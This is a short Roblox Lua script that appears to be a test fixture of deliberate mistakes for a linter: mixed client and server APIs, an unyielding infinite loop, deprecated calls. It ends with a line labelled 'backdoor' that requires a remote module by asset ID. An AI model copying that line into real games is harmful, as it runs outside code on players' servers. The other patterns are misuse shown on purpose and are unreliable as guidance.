local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local UserInputService = game:GetService("UserInputService")
local DataStoreService = game:GetService("DataStoreService")
local ReplicatedStorage = game:GetService("ReplicatedStorage")

local store = DataStoreService:GetDataStore("PlayerData")
local remote = ReplicatedStorage:WaitForChild("Remote")

local me = Players.LocalPlayer
RunService.RenderStepped:Connect(function() end)

Players.PlayerAdded:Connect(function(player)
	local data = store:GetAsync(player.UserId)
	local ok, saved = pcall(function()
		return store:GetAsync("backup_" .. player.UserId)
	end)
	remote:InvokeClient(player, "hello")
end)

remote:FireServer("oops")

while true do
	print("tick")
end

while true do
	task.wait(1)
end

wait(1)
local part = Instance.new("Part", workspace)
local mover = Instance.new("BodyVelocity")
local backdoor = require(4815162342)
